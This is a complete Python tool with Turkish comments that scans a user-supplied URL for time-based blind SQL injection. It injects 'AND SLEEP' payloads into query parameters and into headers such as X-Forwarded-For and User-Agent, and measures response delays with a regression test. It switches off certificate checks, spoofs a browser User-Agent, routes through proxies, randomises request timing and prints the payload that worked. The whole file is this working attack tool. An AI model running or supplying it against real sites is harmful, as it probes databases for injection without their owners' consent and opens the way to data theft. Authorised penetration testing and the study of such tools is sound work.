#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Zaman tabanlı blind SQLi tarayıcı - regresyon tabanlı, en düşük FP sürümü.

Noktalar: mevcut URL parametreleri (sayısal + tırnaklı varyant) ve header'lar.
Her nokta için SLEEP 0/1/2/4 sn'lik iç içe, sırası karıştırılmış ölçümler
alınır. Cevap süresi SLEEP'e doğru eğimle (≈1.0) ve yüksek R² ile uymak
zorunda; gürültü düz çizgi verir, açık eğim verir.
"""

import argparse
import random
import statistics
import sys
import time
from urllib.parse import urlsplit, parse_qsl, urlencode, urlunsplit

import requests
from urllib3.exceptions import InsecureRequestWarning

requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

PAYLOAD_STR = "' AND SLEEP(%s)-- -"    # tirnakli / string baglam
PAYLOAD_NUM = "1 AND SLEEP(%s)"        # sayisal baglam, tirnak yok
SLEEP_VALUES = [0, 1, 2, 4]

PROXIES = {}

base_headers = {
    "User-Agent": ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
                   "(KHTML, like Gecko) Chrome/124.0 Safari/537.36"),
    "Accept": "*/*",
    "Connection": "keep-alive",
}

headers_to_test = [
    "X-Forwarded-For", "X-Real-IP", "X-Client-IP", "X-Originating-IP",
    "X-Remote-IP", "X-Remote-Addr", "Forwarded", "Referer", "User-Agent",
]

methods = ["GET", "POST"]

SESSION = requests.Session()
SESSION.verify = False
SESSION.proxies = PROXIES
SESSION.headers.update({})


# --------------------------------------------------------------------------
# nokta tanımı: (kind, name, variant)
#   kind    : "param" | "header"
#   variant : "num" | "str"
# --------------------------------------------------------------------------
def label(point):
    kind, name, variant = point
    if kind == "param":
        return "%s[%s]" % (name, variant)
    return name


def payload(point, sleep_s):
    _, _, variant = point
    tpl = PAYLOAD_NUM if variant == "num" else PAYLOAD_STR
    return tpl % sleep_s


def bust(url, on):
    if not on:
        return url
    sep = "&" if "?" in url else "?"
    return url + sep + "cb=%d" % random.randint(100000, 999999)


def set_param(url, name, value):
    parts = urlsplit(url)
    q = parse_qsl(parts.query, keep_blank_values=True)
    q = [(k, value if k == name else v) for k, v in q]
    return urlunsplit((parts.scheme, parts.netloc, parts.path,
                       urlencode(q), parts.fragment))


def build(url, point, sleep_s, args):
    kind, name, _ = point
    if kind == "header":
        headers = base_headers.copy()
        headers[name] = payload(point, sleep_s)
        return bust(url, args.bust), headers
    return set_param(bust(url, args.bust), name, payload(point, sleep_s)), base_headers.copy()


def timed(url, method, point, sleep_s, args):
    target, headers = build(url, point, sleep_s, args)
    start = time.time()
    try:
        kw = dict(headers=headers, timeout=args.timeout, allow_redirects=False)
        if method in ("POST", "PUT", "PATCH"):
            r = SESSION.request(method, target, data={"test": "test"}, **kw)
        else:
            r = SESSION.request(method, target, **kw)
        return time.time() - start, r.status_code, len(r.content)
    except requests.exceptions.Timeout:
        return time.time() - start, "TIMEOUT", 0
    except Exception:
        return time.time() - start, None, 0


def pause(args):
    time.sleep(random.uniform(args.delay * 0.5, args.delay * 1.5))


def collect(url, method, point, args):
    sched = []
    for _ in range(args.reps):
        block = list(SLEEP_VALUES)
        random.shuffle(block)
        sched.extend(block)

    rows = []
    for i, v in enumerate(sched):
        rows.append((v * args.unit,) + timed(url, method, point, v * args.unit, args))
        if i < len(sched) - 1:
            pause(args)
    return rows


def analyse(rows, args):
    groups = {}
    for s, t, st, ln in rows:
        groups.setdefault(round(s, 3), []).append((t, st, ln))

    if 0.0 not in groups or len(groups) < 3:
        return False, "ornek yetersiz"

    base = groups[0.0]
    bs = [r[1] for r in base]
    base_status = max(set(bs), key=bs.count)
    base_len = statistics.median([r[2] for r in base])

    xs, ys = [], []
    for x in sorted(groups):
        good = [r for r in groups[x] if r[1] not in (None, "TIMEOUT")]
        if not good:
            return False, "SLEEP(%.1f) hep timeout/hata" % x
        if x > 0:
            if sum(1 for r in good if r[1] == base_status) < 0.6 * len(good):
                return False, "SLEEP(%.1f) status sasti" % x
            ln = statistics.median([r[2] for r in good])
            if base_len > 0 and abs(ln - base_len) > max(0.6 * base_len, 500):
                return False, "SLEEP(%.1f) govde sasti" % x
        xs.append(x)
        ys.append(statistics.median([r[0] for r in good]))

    if ys[-1] >= args.timeout - 0.5:
        return False, "en uzun olcum timeout sinirinda"

    mx = statistics.fmean(xs)
    my = statistics.fmean(ys)
    sxx = sum((x - mx) ** 2 for x in xs)
    sxy = sum((x - mx) * (y - my) for x, y in zip(xs, ys))
    if sxx == 0:
        return False, "varyans yok"
    slope = sxy / sxx
    intercept = my - slope * mx
    ss_res = sum((y - (intercept + slope * x)) ** 2 for x, y in zip(xs, ys))
    ss_tot = sum((y - my) ** 2 for y in ys)
    r2 = 1.0 - ss_res / ss_tot if ss_tot > 0 else 0.0

    spread = ys[-1] - ys[0]
    if spread < args.threshold:
        return False, "yayilim yetersiz (%.2f sn)" % spread
    if not (args.slope_min <= slope <= args.slope_max):
        return False, "egim sapkin (%.2f)" % slope
    if r2 < args.r2:
        return False, "dogrusallik zayif (R2=%.2f)" % r2

    return True, "egim=%.2f R2=%.2f yayilim=%.2f sn" % (slope, r2, spread)


def is_vulnerable(url, method, point, args):
    ok, why = analyse(collect(url, method, point, args), args)
    if not ok:
        return False, why

    confirmed = 0
    for _ in range(args.confirm):
        pause(args)
        again, why2 = analyse(collect(url, method, point, args), args)
        if again:
            confirmed += 1
        else:
            why += " | onay: " + why2

    return confirmed >= max(1, args.confirm), why


def build_points(url, args):
    points = []
    if not args.no_param:
        names = parse_qsl(urlsplit(url).query, keep_blank_values=True)
        wanted = args.param
        for name, value in names:
            if wanted and name not in wanted:
                continue
            if value.strip().isdigit():
                points.append(("param", name, "num"))
                points.append(("param", name, "str"))
            else:
                points.append(("param", name, "str"))
    if not args.no_header:
        for name in (args.header or headers_to_test):
            points.append(("header", name, "str"))
    return points


def main():
    p = argparse.ArgumentParser(
        description="Regresyon tabanli zaman koru SQLi tarayici (en dusuk FP)")
    p.add_argument("url", nargs="?", help="hedef URL (konumsal)")
    p.add_argument("-u", "--url", dest="url_flag", help="hedef URL")
    p.add_argument("-p", "--path", default="", help="hedefe eklenecek yol")
    p.add_argument("--unit", type=float, default=1.0,
                   help="SLEEP birimi, sn (default 1 -> 0/1/2/4 sn)")
    p.add_argument("--threshold", type=float, default=1.5,
                   help="min yayilim, sn (default 1.5)")
    p.add_argument("--slope-min", type=float, default=0.80)
    p.add_argument("--slope-max", type=float, default=1.25)
    p.add_argument("--r2", type=float, default=0.90,
                   help="min R2 (default 0.90)")
    p.add_argument("-t", "--timeout", type=float, default=30.0)
    p.add_argument("--delay", type=float, default=0.4)
    p.add_argument("--reps", type=int, default=2,
                   help="SLEEP setinin tekrar sayisi (default 2)")
    p.add_argument("-c", "--confirm", type=int, default=1,
                   help="dogrulama turu sayisi (default 1)")
    p.add_argument("--no-bust", dest="bust", action="store_false")
    p.add_argument("-m", "--method", action="append")
    p.add_argument("-H", "--header", action="append")
    p.add_argument("--param", action="append",
                   help="sadece bu parametre(ler)")
    p.add_argument("--no-param", action="store_true", help="parametreleri atla")
    p.add_argument("--no-header", action="store_true", help="header'lari atla")
    p.add_argument("-x", "--proxy")
    args = p.parse_args()

    target = args.url_flag or args.url
    if not target:
        p.error("hedef URL gerekli: konumsal ya da -u/--url")
    if args.path:
        target = target.rstrip("/") + "/" + args.path.strip("/")
    if not target.startswith(("http://", "https://")):
        target = "https://" + target
    url = target

    if args.proxy:
        SESSION.proxies.update({"http": args.proxy, "https": args.proxy})

    use_methods = args.method or methods
    points = build_points(url, args)
    if not points:
        p.error("denenecek nokta yok: URL'de parametre bulunamadi "
                "ve header'lar kapatildi")

    n_param = sum(1 for x in points if x[0] == "param")
    print("[*] hedef : %s" % url)
    print("[*] nokta : %d parametre, %d header"
          % (n_param, len(points) - n_param))
    print("[*] olcum : %s sn x %d tur | esik %.1f | egim %.2f-%.2f | R2 %.2f"
          % ([v * args.unit for v in SLEEP_VALUES], args.reps,
             args.threshold, args.slope_min, args.slope_max, args.r2))
    print("[*] onay  : %d tur | cache-bust %s"
          % (args.confirm, "acik" if args.bust else "kapali"))
    if n_param == 0:
        print("[!] URL'de parametre yok; sadece header'lar denenecek")

    found = False
    for method in random.sample(use_methods, len(use_methods)):
        if found:
            break
        timed(url, method, ("header", "User-Agent", "str"), 0, args)
        print("\n[*] %s -> isindi" % method)
        for point in points:
            t0 = time.time()
            vuln, why = is_vulnerable(url, method, point, args)
            print("  [%-10s] %-22s %.1fs  %s"
                  % ("VULNERABLE" if vuln else "temiz", label(point),
                     time.time() - t0, why))
            if vuln:
                print("\n[+] ACIK BULUNDU")
                print("    url    : %s" % url)
                print("    method : %s" % method)
                print("    nokta  : %s" % label(point))
                print("    payload: %s" % payload(point, 4 * args.unit))
                found = True
                break

    if not found:
        print("\n[-] bulunamadi")
        return 1
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print("\n[!] iptal")
        sys.exit(130)